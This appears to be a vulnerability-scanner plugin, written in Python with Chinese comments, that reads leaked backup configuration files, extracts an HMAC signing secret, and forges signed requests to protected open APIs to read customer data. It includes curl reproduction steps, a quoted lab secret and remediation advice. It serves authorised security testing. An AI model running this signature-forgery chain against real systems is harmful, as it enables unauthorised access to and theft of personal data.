# 签名接口绕过：泄露配置里的 HMAC 密钥 → 重放受签名保护的开放接口
#
# 背景（N1–N8 靶场审计 2026-12-07，N3-05）：
#   桂南电力营销系统的开放接口用 HMAC-SHA256 签名保护（X-Timestamp / X-Nonce /
#   X-Sign），未签名返回 403 MISSING_SIGN。但同站 `/backup/application.yml.bak`
#   备份文件把 `sign.secret` 明文留着 —— 拿到密钥就能给任意请求签名，签名保护
#   形同虚设。实测签名后 `GET /api/open/customer` 返回 4000 条客户数据。
#
# 这是一条**链式**能力（配置泄露 → 密钥 → 签名伪造），本插件把它做成可自动验证：
#   1. 取常见备份/配置文件（与 backup_scan 同一批路径），解析出签名密钥；
#   2. 从配置里的 `exclude-urls` / 出现的 `/api/...` 路径推导 API 前缀；
#   3. 对「前缀 + 常见资源名」发无签名请求：命中 MISSING_SIGN/INVALID_SIGN 说明
#      该接口确实受签名保护（防御前置，不能据此判安全）；
#   4. 用密钥按若干 canonical 形式签名后重放：200 + 业务数据行 ⇒ CONFIRMED。
#
# 判定纪律：
#   CONFIRMED  签名接口可达且用泄露密钥签名后读到业务数据
#   SAFE       未发现明文密钥（有签名接口也解不开），或所有候选都不受签名保护
#   UNKNOWN    网络异常 / 没有可解析的签名接口
#
# 安全边界：只做 GET；密钥只在内存中使用，**绝不**写入证据或日志（密钥本身是凭据）。
import hashlib
import hmac
import re
import time
import uuid
from typing import Any, Dict, List, Optional
from urllib.parse import urlsplit

from common.logger import get_logger
from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from lib.auth_surface import _extract_data_rows
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

logger = get_logger(__name__)

# 备份/配置文件候选（与 backup_scan 的目录假设一致）
CONFIG_PATHS = (
    "/backup/application.yml.bak",
    "/backup/application.yml",
    "/backup/application.properties.bak",
    "/application.yml.bak",
    "/config/application.yml.bak",
    "/backup/bootstrap.yml.bak",
)

# 密钥字段名（YAML / properties / JSON 三种写法）
_SECRET_KEYS = (
    "sign.secret",
    "signSecret",
    "sign-secret",
    "sign_key",
    "signKey",
    "appSecret",
    "app-secret",
    "apiSecret",
    "hmacKey",
    "secretKey",
)

# HMAC 相关错误语义：说明「这个接口要求签名」
_SIGN_REQUIRED_HINTS = (
    "missing_sign",
    "invalid_sign",
    "缺少签名",
    "签名校验失败",
    "sign required",
    "signature",
    "nonce",
)

# 签名后要探测的资源名（开放接口常见命名）
RESOURCE_NAMES = ("customer", "customers", "user", "users", "list", "data", "order", "orders", "account")

# API 前缀推导：配置里出现的 /api/... 路径取前两段
_API_PATH_RE = re.compile(r"(/[A-Za-z][\w\-]*(?:/[A-Za-z][\w\-]*)+)")
# YAML `secret: xxx`（在 sign: 段下）与 properties `sign.secret=xxx`
# 注意：值本身可能含 `#`（N3 的密钥就是 GnDl@2022#SignKey），所以不能把 `#`
# 当注释起点截断——只有「空白 + #」才是 YAML 行尾注释。
_YAML_SECRET_RE = re.compile(r"^\s*secret\s*:\s*(.+?)\s*$", re.M)
_YAML_INLINE_COMMENT_RE = re.compile(r"\s+#.*$")
# 同 YAML：properties 的值也可能含 `#`，只有「空白 + #」才是行尾注释
_PROP_SECRET_RE = re.compile(r"^\s*[\w.\-]*secret[\w.\-]*\s*=\s*(.+?)\s*$", re.M | re.I)

MAX_CONFIG_FETCH = 4
MAX_SIGN_ATTEMPTS = 18


class SignedApiBypassPlugin(PluginBase):
    """用泄露配置里的 HMAC 密钥伪造签名（I10，N1–N8 审计新增）"""

    name = "签名接口绕过"
    cve = "N/A"
    severity = "high"
    category = "vuln"
    path_scope = "root"
    vuln_type = "auth"
    supports_waf_bypass = False
    description = (
        "从可访问的备份/配置文件中解析签名密钥，推导受签名保护的开放接口前缀，"
        "用该密钥生成合法签名重放；能读到业务数据即证明签名保护可被绕过"
    )
    fix = "备份文件必须移出 Web 根并打码密钥；签名密钥入密钥管理服务并定期轮换"
    fix_detail = (
        "【密钥管理】sign.secret 从配置文件迁到 KMS/环境变量，禁止明文入库\n"
        "【备份管控】备份文件放 Web 根之外，或下载前强制鉴权：\n"
        "  location /backup/ { deny all; }\n"
        "【轮换】密钥泄露后立即轮换，并对历史签名做审计\n"
        "【最小暴露】开放接口按需收敛字段，避免一次返回全量客户数据\n"
        "【合规】OWASP A02:2021 加密机制失效 / A05:2021 安全配置错误；等保 2.0 8.1.4"
    )
    reproduce = (
        "# 1. 读取备份配置，拿到 sign.secret（此处省略具体值）\n"
        'curl -s "http://target/backup/application.yml.bak"\n'
        "\n"
        "# 2. 按 canonical 规则签名：METHOD\\nURI\\nsortedQuery\\nX-Timestamp\\nX-Nonce\n"
        "#    X-Sign = HMAC-SHA256(secret, canonical).hexdigest()\n"
        "\n"
        "# 3. 带签名重放：\n"
        'curl -i -H "X-Timestamp: <ts>" -H "X-Nonce: <nonce>" -H "X-Sign: <sig>" \\\n'
        '  "http://target/api/open/customer"\n'
        "\n"
        "# 预期响应：无签名 HTTP 403（MISSING_SIGN）；正确签名后 HTTP 200 + 客户数据\n"
        "# 判定：签名后能读到业务数据 ⇒ 签名保护被绕过"
    )
    affected_versions = ""
    cvss_vector = "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N"
    compliance = "等保2.0:8.1.4;OWASP:A02:2021"

    def verify(self, target: str, session: Any) -> ScanResult:
        """取配置 → 解析密钥与前缀 → 探测签名接口 → 签名重放"""
        config = self._fetch_config(target, session)
        if config is None:
            return self._unknown("未发现可访问的备份/配置文件，无法获取签名密钥", UnknownReason.ENDPOINT_ABSENT)

        secret = _extract_secret(config)
        prefixes = _api_prefixes(config)
        if not prefixes:
            return self._unknown(
                "配置文件中未发现 /api/... 形式的接口路径，无法推导签名接口前缀",
                UnknownReason.INSUFFICIENT_EVIDENCE,
            )
        if not secret:
            # 有配置但密钥被打码（N3 safe 姿态）：诚实判 UNKNOWN，不冒充 SAFE
            return self._unknown(
                "配置文件可访问但未解析出明文签名密钥（可能已打码），无法验证签名是否可绕过",
                UnknownReason.INSUFFICIENT_EVIDENCE,
            )

        candidates = _candidate_endpoints(target, prefixes)
        signed_seen = False
        for url in candidates[:MAX_SIGN_ATTEMPTS]:
            try:
                result, requires_sign = self._try_sign(session, url, secret)
            except Exception:  # noqa: BLE001 - 单端点异常不中断
                logger.debug("签名接口探测异常: %s", url, exc_info=True)
                continue
            if result is not None:
                return result
            signed_seen = signed_seen or requires_sign

        if signed_seen:
            # 确认了「签名接口存在且密钥来自泄露配置」，但所有 canonical 形式都没通过：
            # 只能说明本插件没猜中算法细节，不能判 SAFE
            return self._unknown(
                "已确认接口要求签名且密钥来自泄露配置，但未能构造出被接受的签名（canonical 形式可能不同），不予判定",
                UnknownReason.INSUFFICIENT_EVIDENCE,
            )
        emit(no("不存在签名接口绕过"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_SAFE,
            url=target,
            evidence="配置中虽有密钥，但候选接口均未呈现「缺少签名」的拒绝语义，无法证明签名保护被绕过",
        )

    def _fetch_config(self, target: str, session: Any) -> Optional[str]:
        """取第一份可访问的备份/配置文件正文"""
        for path in CONFIG_PATHS[:MAX_CONFIG_FETCH]:
            try:
                resp = session.get(join_url(target, path))
            except Exception:  # noqa: BLE001
                continue
            if int(getattr(resp, "status_code", 0) or 0) != 200:
                continue
            body = getattr(resp, "text", "") or ""
            if len(body) < 20:
                continue
            return body
        return None

    def _try_sign(self, session: Any, url: str, secret: str):
        """对单端点：先无签名确认「要求签名」，再逐 canonical 形式签名重放

        Returns:
            (ScanResult|None, requires_sign: bool)
        """
        base = session.get(url)
        base_code = int(getattr(base, "status_code", 0) or 0)
        base_body = (getattr(base, "text", "") or "").lower()
        requires_sign = base_code in (401, 403) and any(h in base_body for h in _SIGN_REQUIRED_HINTS)
        if not requires_sign:
            return None, False

        for template in _canonical_variants():
            headers = _signed_headers(secret, url, template)
            try:
                resp = session.get(url, headers=headers)
            except Exception:  # noqa: BLE001
                continue
            code = int(getattr(resp, "status_code", 0) or 0)
            body = getattr(resp, "text", "") or ""
            if not (200 <= code < 300):
                continue
            rows = _extract_data_rows(body)
            if not rows:
                continue
            emit(ok("存在签名接口绕过"))
            return (
                ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=(
                        f"无签名请求返回 HTTP {base_code}（要求签名），"
                        f"用泄露配置文件中的 HMAC 密钥签名后返回 HTTP {code} 并解析到 {len(rows)} 条业务数据"
                        "⇒ 签名保护可被绕过（密钥值未输出）"
                    ),
                    extra={"vuln_type": self.vuln_type},
                    fix=self.fix,
                ),
                True,
            )
        return None, True

    def _unknown(self, evidence: str, reason) -> ScanResult:
        emit(no("签名接口绕过（无法判定）"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            evidence=evidence,
            unknown_reason=reason.value,
        )


# ── 模块级辅助 ──────────────────────────────────────────────────


def _extract_secret(config: str) -> str:
    """从配置正文里解析签名密钥；没有则返回空串"""
    match = _YAML_SECRET_RE.search(config)
    if match:
        value = _YAML_INLINE_COMMENT_RE.sub("", match.group(1)).strip().strip("'\"")
        if len(value) >= 6:
            return value
    match = _PROP_SECRET_RE.search(config)
    if match:
        value = _YAML_INLINE_COMMENT_RE.sub("", match.group(1)).strip().strip("'\"")
        if len(value) >= 6:
            return value
    # 兜底：显式字段名后跟值（JSON 风格 "signSecret":"xxx"）
    for key in _SECRET_KEYS:
        pattern = re.compile(r'"?' + re.escape(key) + r'"?\s*[:=]\s*"?([^\s",#]+)', re.I)
        match = pattern.search(config)
        if match:
            value = match.group(1).strip().strip("'\"")
            if len(value) >= 6:
                return value
    return ""


def _api_prefixes(config: str) -> List[str]:
    """从配置里推导 API 前缀（/api/open/version → /api/open）"""
    out: List[str] = []
    for match in _API_PATH_RE.finditer(config):
        path = match.group(1)
        segs = [s for s in path.split("/") if s]
        if len(segs) < 2:
            continue
        prefix = "/" + "/".join(segs[:2])
        if prefix not in out:
            out.append(prefix)
    # 常见约定补充（配置里可能只写了 exclude-urls 的完整路径）
    for fallback in ("/api/open", "/api/v1", "/open"):
        if fallback not in out:
            out.append(fallback)
    return out[:3]


def _candidate_endpoints(target: str, prefixes: List[str]) -> List[str]:
    """前缀 × 资源名 组合出候选接口"""
    out: List[str] = []
    for prefix in prefixes:
        for name in RESOURCE_NAMES:
            out.append(join_url(target, f"{prefix}/{name}"))
    return out


# canonical 模板（按命中概率排序）：{method} {uri} {query} {ts} {nonce} {with_query}
# N3 用的是第一条：METHOD\nURI\nsortedQuery\nX-Timestamp\nX-Nonce。
CANONICAL_TEMPLATES = (
    "{method}\n{uri}\n{query}\n{ts}\n{nonce}",
    "{method}|{uri}|{query}|{ts}|{nonce}",
    "{method}{uri}{query}{ts}{nonce}",
    "{method}\n{with_query}\n{ts}\n{nonce}",
    "{uri}\n{query}\n{ts}\n{nonce}",
    "{uri}{ts}{nonce}",
    "{ts}{nonce}",
)


def _canonical_variants():
    """可用的 canonical 形式（字符串模板迭代器）

    只支持一种实现容易漏判：不同团队的签名实现（分隔符、是否含 query、
    是否含 method）差异很大，逐一尝试才算「尽力验证」。
    """
    for template in CANONICAL_TEMPLATES:
        yield template


def _sorted_query(query: str) -> str:
    """查询串按 key 排序后重建（多数签名实现对参数做规范化）"""
    if not query:
        return ""
    pairs = []
    for item in query.split("&"):
        if not item:
            continue
        key, _, value = item.partition("=")
        pairs.append((key, value))
    pairs.sort()
    return "&".join(f"{k}={v}" for k, v in pairs)


def _signed_headers(secret: str, url: str, canonical_template: str) -> Dict[str, str]:
    """生成带签名的请求头（时间戳为当前秒，nonce 随机）"""
    ts = str(int(time.time()))
    nonce = uuid.uuid4().hex[:16]
    parts = urlsplit(url)
    values = {
        "method": "GET",
        "uri": parts.path or "/",
        "query": _sorted_query(parts.query),
        "ts": ts,
        "nonce": nonce,
        "with_query": (parts.path or "/") + (("?" + parts.query) if parts.query else ""),
    }
    canonical = canonical_template.format(**values)
    signature = hmac.new(secret.encode("utf-8"), canonical.encode("utf-8"), hashlib.sha256).hexdigest()
    return {"X-Timestamp": ts, "X-Nonce": nonce, "X-Sign": signature}


__all__ = ["SignedApiBypassPlugin"]
